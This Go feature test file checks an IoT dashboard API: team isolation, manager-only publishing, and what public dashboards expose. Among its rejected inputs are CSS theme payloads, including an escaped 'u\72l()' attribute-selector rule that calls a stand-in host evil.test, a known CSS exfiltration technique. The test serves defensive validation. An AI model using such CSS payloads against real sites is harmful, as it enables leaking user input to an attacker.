package feature_test

import (
	"fmt"
	"math"
	"net/http"
	"testing"
	"time"

	"go.laravel.com/db"
	"go.laravel.com/model"

	"app/actions"
	"app/models"
	"app/tests"
)

type dashboardResp struct {
	Dashboard models.Dashboard `json:"dashboard"`
}

type dashboardListResp struct {
	Dashboards []models.Dashboard `json:"dashboards"`
}

func dashboardSpec(elements map[string]any) map[string]any {
	children := []string{}
	for key := range elements {
		children = append(children, key)
	}
	all := map[string]any{"root": map[string]any{"type": "Grid", "props": map[string]any{"columns": 2}, "children": children}}
	for key, el := range elements {
		all[key] = el
	}
	return map[string]any{"root": "root", "elements": all}
}

func TestDashboardsOnlyReachTheTeamsOwnDevices(t *testing.T) {
	client := tests.New(t)
	ctx := client.Context()
	team, _ := newTeam(t, ctx)
	other, _ := newTeam(t, ctx)
	authed := client.WithToken(newToken(t, ctx, team, models.TokenScopeAdmin))
	otherAuthed := client.WithToken(newToken(t, ctx, other, models.TokenScopeAdmin))

	lamp := authed.PostJSON("/api/v1/devices", map[string]any{"name": "lamp"}).AssertCreated().JSON[deviceResp]().Device
	theirs := otherAuthed.PostJSON("/api/v1/devices", map[string]any{"name": "theirs"}).AssertCreated().JSON[deviceResp]().Device

	spec := dashboardSpec(map[string]any{
		"light": map[string]any{"type": "DeviceControl", "props": map[string]any{"device": lamp.ID, "component": "light"}, "children": []any{}},
	})
	spec["theme"] = map[string]any{"preset": "midnight", "colors": map[string]any{"accent": "oklch(0.8 0.15 250)"}, "radius": 12,
		"css": `[data-type="Card"] > * { box-shadow: 0 0 24px var(--color-accent); content: "→" }`}
	created := authed.PostJSON("/api/v1/dashboards", map[string]any{"name": "Living room", "spec": spec}).
		AssertCreated().JSON[dashboardResp]().Dashboard
	if created.Name != "Living room" || created.Version != 1 || created.Public {
		t.Fatalf("unexpected dashboard: %+v", created)
	}

	invalid := map[string]map[string]any{
		"another team's device": dashboardSpec(map[string]any{
			"x": map[string]any{"type": "DeviceValue", "props": map[string]any{"device": theirs.ID, "variable": "temp"}, "children": []any{}},
		}),
		"another team's device in a state path": dashboardSpec(map[string]any{
			"x": map[string]any{"type": "Text", "props": map[string]any{"text": map[string]any{"$state": fmt.Sprintf("/devices/%d/variables/temp", theirs.ID)}}, "children": []any{}},
		}),
		"a missing child": {"root": "root", "elements": map[string]any{"root": map[string]any{"type": "Grid", "props": map[string]any{}, "children": []any{"ghost"}}}},
		"a cycle": {"root": "a", "elements": map[string]any{
			"a": map[string]any{"type": "Stack", "props": map[string]any{}, "children": []any{"b"}},
			"b": map[string]any{"type": "Stack", "props": map[string]any{}, "children": []any{"a"}},
		}},
		"an element not under the root": {"root": "root", "elements": map[string]any{
			"root":  map[string]any{"type": "Grid", "props": map[string]any{}, "children": []any{}},
			"stray": map[string]any{"type": "DeviceValue", "props": map[string]any{"device": lamp.ID, "variable": "temp"}, "children": []any{"stray"}},
		}},
		"a theme that loads a URL": func() map[string]any {
			s := dashboardSpec(map[string]any{})
			s["theme"] = map[string]any{"colors": map[string]any{"canvas": "url(https://evil.test/x.png)"}}
			return s
		}(),
		"theme CSS that loads a URL through an escape": func() map[string]any {
			s := dashboardSpec(map[string]any{})
			s["theme"] = map[string]any{"css": `input[value^="a"] { background: u\72l(https://evil.test/a) }`}
			return s
		}(),
		"a device action in watch": dashboardSpec(map[string]any{
			"x": map[string]any{"type": "Text", "props": map[string]any{"text": "hi"}, "children": []any{}, "watch": map[string]any{
				"/devices/1/online": map[string]any{"action": "atom.callFunction", "params": map[string]any{"device": lamp.ID, "function": "reboot"}},
			}},
		}),
		"a device action with a dynamic device": dashboardSpec(map[string]any{
			"x": map[string]any{"type": "Button", "props": map[string]any{"label": "Go"}, "children": []any{}, "on": map[string]any{
				"press": map[string]any{"action": "atom.callFunction", "params": map[string]any{"device": map[string]any{"$state": "/pick"}, "function": "on"}},
			}},
		}),
	}
	for name, bad := range invalid {
		res := authed.PostJSON("/api/v1/dashboards", map[string]any{"name": "Bad", "spec": bad})
		if res.Status != http.StatusUnprocessableEntity {
			t.Errorf("a spec with %s: want 422, got %d: %s", name, res.Status, res.Body)
		}
	}

	path := fmt.Sprintf("/api/v1/dashboards/%d", created.ID)
	patched := authed.PatchJSON(path, map[string]any{
		"version": 1,
		"patch": []map[string]any{
			{"op": "add", "path": "/elements/title", "value": map[string]any{"type": "Heading", "props": map[string]any{"text": "Lights"}, "children": []any{}}},
			{"op": "add", "path": "/elements/root/children/0", "value": "title"},
		},
	}).AssertOK().JSON[dashboardResp]().Dashboard
	children := patched.Spec.V["elements"].(map[string]any)["root"].(map[string]any)["children"].([]any)
	if patched.Version != 2 || len(children) != 2 || children[0] != "title" {
		t.Fatalf("patch was not applied in order: version %d, children %v", patched.Version, children)
	}
	authed.PatchJSON(path, map[string]any{"version": 1, "name": "Stale"}).AssertStatus(http.StatusConflict)
	authed.PatchJSON(path, map[string]any{"patch": []map[string]any{{"op": "remove", "path": "/elements/nope"}}}).
		AssertStatus(http.StatusUnprocessableEntity)

	otherAuthed.GetJSON(path).AssertNotFound()
	otherAuthed.PatchJSON(path, map[string]any{"name": "Mine"}).AssertNotFound()
	otherAuthed.DeleteJSON(path).AssertNotFound()
	if n := len(otherAuthed.GetJSON("/api/v1/dashboards").AssertOK().JSON[dashboardListResp]().Dashboards); n != 0 {
		t.Fatalf("other team sees %d dashboards", n)
	}

	authed.DeleteJSON(path).AssertNoContent()
	authed.GetJSON(path).AssertNotFound()
}

func TestOnlyManagersPublishDashboards(t *testing.T) {
	client := tests.New(t)
	ctx := client.Context()
	team, _ := newTeam(t, ctx)
	user := newMember(t, ctx, team, models.RoleMember)
	member := client.ActingAs(&user)
	admin := client.WithToken(newToken(t, ctx, team, models.TokenScopeAdmin))

	member.PostJSON("/api/v1/dashboards", map[string]any{"name": "Mine", "slug": "mine", "public": true}).AssertForbidden()
	created := member.PostJSON("/api/v1/dashboards", map[string]any{"name": "Mine"}).AssertCreated().JSON[dashboardResp]().Dashboard
	path := fmt.Sprintf("/api/v1/dashboards/%d", created.ID)
	member.PatchJSON(path, map[string]any{"slug": "mine", "public": true}).AssertForbidden()

	admin.PatchJSON(path, map[string]any{"public": true}).AssertStatus(http.StatusUnprocessableEntity)
	admin.PatchJSON(path, map[string]any{"slug": "mine", "public": true}).AssertOK()
	admin.PostJSON("/api/v1/dashboards", map[string]any{"name": "Copy", "slug": "mine"}).AssertStatus(http.StatusUnprocessableEntity)

	// Once published, the spec decides what visitors reach, so members can't change it.
	member.PatchJSON(path, map[string]any{"spec": map[string]any{}}).AssertForbidden()
	member.PatchJSON(path, map[string]any{"name": "Renamed"}).AssertOK()
}

func TestPublishedDashboardsExposeOnlyWhatTheirSpecReaches(t *testing.T) {
	client := tests.New(t)
	ctx := client.Context()
	team, _ := newTeam(t, ctx)
	authed := client.WithToken(newToken(t, ctx, team, models.TokenScopeAdmin))

	porch := authed.PostJSON("/api/v1/devices", map[string]any{"name": "porch"}).AssertCreated().JSON[deviceResp]().Device
	shed := authed.PostJSON("/api/v1/devices", map[string]any{"name": "shed"}).AssertCreated().JSON[deviceResp]().Device
	for key, value := range map[string]any{"temp": 21.5, "light_on": true, "wifi_password": "hunter2", "mode": "eco"} {
		if _, err := actions.UpsertVariable(ctx, porch.ID, key, value); err != nil {
			t.Fatal(err)
		}
	}
	if err := model.Update(ctx, &porch, db.Values{"components_json": `[{"name":"light","type":"light","function":"light","states":{"power":"light_on"}}]`}); err != nil {
		t.Fatal(err)
	}

	spec := dashboardSpec(map[string]any{
		"light": map[string]any{"type": "DeviceControl", "props": map[string]any{"device": porch.ID, "component": "light"}, "children": []any{}},
		"temp":  map[string]any{"type": "DeviceValue", "props": map[string]any{"device": porch.ID, "variable": "temp"}, "children": []any{}},
		"mode": map[string]any{"type": "Button", "props": map[string]any{"label": "Eco"}, "children": []any{}, "on": map[string]any{
			"press": map[string]any{"action": "atom.setVariable", "params": map[string]any{"device": porch.ID, "variable": "mode", "value": "eco"}},
		}},
		"beep": map[string]any{"type": "Button", "props": map[string]any{"label": "Beep"}, "children": []any{}, "on": map[string]any{
			"press": map[string]any{"action": "atom.callFunction", "params": map[string]any{"device": porch.ID, "function": "beep", "arg": "short"}},
		}},
	})
	created := authed.PostJSON("/api/v1/dashboards", map[string]any{"name": "Porch", "spec": spec}).AssertCreated().JSON[dashboardResp]().Dashboard
	path := fmt.Sprintf("/api/v1/dashboards/%d", created.ID)

	visitor := client
	visitor.GetJSON("/d/porch/state").AssertNotFound()

	authed.PatchJSON(path, map[string]any{"slug": "porch", "public": true}).AssertOK()
	state := visitor.GetJSON("/d/porch/state").AssertOK().JSON[struct {
		Devices []actions.PublicDevice `json:"devices"`
	}]()
	if len(state.Devices) != 1 || state.Devices[0].ID != porch.ID {
		t.Fatalf("want only the porch device, got %+v", state.Devices)
	}
	vars := state.Devices[0].Variables
	if vars["temp"] != 21.5 || vars["light_on"] != true || vars["mode"] != "eco" {
		t.Fatalf("missing a reached variable: %v", vars)
	}
	if _, leaked := vars["wifi_password"]; leaked {
		t.Fatalf("a variable the spec doesn't reach was exposed: %v", vars)
	}
	visitor.GetJSON(fmt.Sprintf("/d/porch/devices/%d/variables/temp/history", porch.ID)).AssertOK()
	visitor.GetJSON(fmt.Sprintf("/d/porch/devices/%d/variables/wifi_password/history", porch.ID)).AssertNotFound()
	visitor.GetJSON(fmt.Sprintf("/d/porch/devices/%d/variables/temp/history", shed.ID)).AssertNotFound()

	setMode := map[string]any{"action": "atom.setVariable", "device": porch.ID, "variable": "mode", "value": "away"}
	visitor.PostJSON("/d/porch/actions", setMode).AssertForbidden()

	authed.PatchJSON(path, map[string]any{"interactive": true}).AssertOK()
	visitor.PostJSON("/d/porch/actions", setMode).AssertOK()
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.setVariable", "device": porch.ID, "variable": "wifi_password", "value": "x"}).AssertNotFound()
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.callFunction", "device": porch.ID, "function": "reboot"}).AssertNotFound()
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.setVariable", "device": shed.ID, "variable": "mode", "value": "x"}).AssertNotFound()
	// A button's function runs only with the argument the spec gives it.
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.callFunction", "device": porch.ID, "function": "beep", "arg": "long"}).AssertNotFound()
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.callFunction", "device": porch.ID, "function": "beep", "arg": "short"}).
		AssertStatus(http.StatusServiceUnavailable)
	// The light's own function is reachable through its control; the device is offline, so the call fails there.
	visitor.PostJSON("/d/porch/actions", map[string]any{"action": "atom.callFunction", "device": porch.ID, "function": "light", "arg": "on"}).
		AssertStatus(http.StatusServiceUnavailable)

	authed.PatchJSON(path, map[string]any{"public": false}).AssertOK()
	visitor.GetJSON("/d/porch/state").AssertNotFound()
}

func TestPublishedDashboardsShowTheLatestEventTheirSpecReaches(t *testing.T) {
	client := tests.New(t)
	ctx := client.Context()
	team, _ := newTeam(t, ctx)
	authed := client.WithToken(newToken(t, ctx, team, models.TokenScopeAdmin))

	sw := authed.PostJSON("/api/v1/devices", map[string]any{"name": "switch"}).AssertCreated().JSON[deviceResp]().Device
	other := authed.PostJSON("/api/v1/devices", map[string]any{"name": "other"}).AssertCreated().JSON[deviceResp]().Device
	publish := func(device int64, name, data string, private bool, at time.Time) {
		t.Helper()
		if err := model.Create(ctx, &models.DeviceEvent{
			TeamID: team.ID, Name: name, Data: data, SourceDeviceID: &device, Private: private, PublishedAt: at,
		}); err != nil {
			t.Fatal(err)
		}
	}
	start := time.Now().Add(-time.Hour)
	publish(sw.ID, "switch/state", `{"state":"off"}`, false, start)
	publish(sw.ID, "switch/state", `{"state":"on"}`, false, start.Add(time.Minute))
	// Newer, but private, from another device, or under a name the spec doesn't show.
	publish(sw.ID, "switch/state", `{"state":"secret"}`, true, start.Add(2*time.Minute))
	publish(other.ID, "switch/state", `{"state":"other"}`, false, start.Add(3*time.Minute))
	publish(sw.ID, "switch/debug", `wifi=hunter2`, false, start.Add(4*time.Minute))
	// Events from the CLI or an app have no source device; a widget without a device shows the latest public one.
	cli := func(data string, private bool, at time.Time) {
		t.Helper()
		if err := model.Create(ctx, &models.DeviceEvent{TeamID: team.ID, Name: "door/open", Data: data, SourceName: "cli", Private: private, PublishedAt: at}); err != nil {
			t.Fatal(err)
		}
	}
	cli("front", false, start)
	publish(other.ID, "door/open", "back", false, start.Add(time.Minute))
	cli("secret", true, start.Add(2*time.Minute))

	spec := dashboardSpec(map[string]any{
		"last":  map[string]any{"type": "DeviceEvent", "props": map[string]any{"device": sw.ID, "event": "switch/state", "field": "state"}, "children": []any{}},
		"never": map[string]any{"type": "DeviceEvent", "props": map[string]any{"device": sw.ID, "event": "switch/boot"}, "children": []any{}},
		"door":  map[string]any{"type": "DeviceEvent", "props": map[string]any{"event": "door/open"}, "children": []any{}},
	})
	created := authed.PostJSON("/api/v1/dashboards", map[string]any{"name": "Switch", "spec": spec}).AssertCreated().JSON[dashboardResp]().Dashboard
	authed.PatchJSON(fmt.Sprintf("/api/v1/dashboards/%d", created.ID), map[string]any{"slug": "switch", "public": true}).AssertOK()

	state := client.GetJSON("/d/switch/state").AssertOK().JSON[struct {
		Events []actions.PublicEvent `json:"events"`
	}]()
	if len(state.Events) != 2 {
		t.Fatalf("want the switch's switch/state and the latest door/open, got %+v", state.Events)
	}
	if got := state.Events[0]; got.Device != sw.ID || got.Name != "switch/state" || got.Data != `{"state":"on"}` {
		t.Fatalf("want the switch's latest public switch/state, got %+v", got)
	}
	if got := state.Events[1]; got.Device != 0 || got.Name != "door/open" || got.Data != "back" {
		t.Fatalf("want the latest public door/open from any source, got %+v", got)
	}
}

func TestVariableHistoryChartsNumbersAndSwitches(t *testing.T) {
	client := tests.New(t)
	ctx := client.Context()
	team, _ := newTeam(t, ctx)
	other, _ := newTeam(t, ctx)
	authed := client.WithToken(newToken(t, ctx, team, models.TokenScopeAdmin))
	otherAuthed := client.WithToken(newToken(t, ctx, other, models.TokenScopeAdmin))

	device := authed.PostJSON("/api/v1/devices", map[string]any{"name": "porch"}).AssertCreated().JSON[deviceResp]().Device
	put := func(key string, value any) {
		t.Helper()
		authed.PutJSON(fmt.Sprintf("/api/v1/devices/%d/variables/%s", device.ID, key), map[string]any{"value": value}).AssertOK()
	}
	history := func(key string) actions.VariableHistory {
		t.Helper()
		return authed.GetJSON(fmt.Sprintf("/api/v1/devices/%d/variables/%s/history?hours=6", device.ID, key)).AssertOK().JSON[actions.VariableHistory]()
	}

	// Every switch change counts, and repeating a value is not a change.
	for _, on := range []bool{true, false, false, true} {
		put("history_power", on)
	}
	put("history_temp", 21.5)
	put("history_temp", 40)
	put("history_mode", "eco")

	power := history("history_power")
	if power.Step != (6*60*60*1000)/60 || len(power.Points) != 1 || math.Abs(power.Points[0].V-2.0/3) > 1e-9 {
		t.Fatalf("unexpected power history: %+v", power)
	}
	// A sensor's samples are throttled, so the immediate second reading is dropped.
	if temp := history("history_temp"); len(temp.Points) != 1 || temp.Points[0].V != 21.5 {
		t.Fatalf("unexpected temperature history: %+v", temp)
	}
	if mode := history("history_mode"); len(mode.Points) != 0 {
		t.Fatalf("text variables have no history: %+v", mode)
	}

	// A value set before the window still holds at its start.
	old := models.VariableSample{DeviceID: device.ID, Key: "history_old", Value: 7, SampledAt: time.Now().Add(-10 * time.Hour)}
	if err := model.Create(ctx, &old); err != nil {
		t.Fatal(err)
	}
	if h := history("history_old"); len(h.Points) != 1 || h.Points[0].T != h.From || h.Points[0].V != 7 {
		t.Fatalf("the window should open with the earlier value: %+v", h)
	}

	otherAuthed.GetJSON(fmt.Sprintf("/api/v1/devices/%d/variables/history_power/history", device.ID)).AssertNotFound()
	if h := authed.GetJSON(fmt.Sprintf("/api/v1/devices/%d/variables/history_power/history?hours=500", device.ID)).AssertOK().JSON[actions.VariableHistory](); h.Step != (24*60*60*1000)/60 {
		t.Fatalf("an out-of-range window should fall back to a day: %+v", h)
	}
}
